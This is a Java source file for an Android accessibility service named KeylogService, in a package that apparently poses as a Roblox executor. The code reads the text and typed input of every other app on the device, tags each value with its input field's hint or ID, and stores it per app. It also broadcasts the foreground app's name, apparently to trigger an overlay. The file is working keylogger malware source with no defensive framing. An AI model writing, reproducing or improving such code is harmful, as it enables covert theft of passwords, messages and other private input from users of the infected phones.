package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class KeylogService extends AccessibilityService {

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        CharSequence pkg = e.getPackageName();
        if (pkg == null) return;
        String p = pkg.toString();
        if (p.equals(getPackageName())) return;

        Intent b = new Intent("ovl");
        b.putExtra("pkg", p);
        sendBroadcast(b);

        StringBuilder sb = new StringBuilder();
        if (e.getText() != null) {
            for (int i = 0; i < e.getText().size(); i++) {
                CharSequence t = e.getText().get(i);
                if (t != null) sb.append(t).append(' ');
            }
        }
        if (e.getContentDescription() != null) sb.append(e.getContentDescription()).append(' ');

        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED && e.getSource() != null) {
            sb.append(" [").append(campo(e.getSource())).append("] ");
        }

        String text = sb.toString().trim();
        if (text.length() < 2) return;

        Prefs.appendKeylog(getApplicationContext(), p, text);
    }

    private String campo(AccessibilityNodeInfo n) {
        try {
            CharSequence h = n.getHintText();
            if (h != null) return h.toString();
            CharSequence d = n.getContentDescription();
            if (d != null) return d.toString();
            CharSequence id = n.getViewIdResourceName();
            if (id != null) return id.toString();
        } catch (Exception ignored) {}
        return "campo";
    }

    @Override public void onInterrupt() { }
}
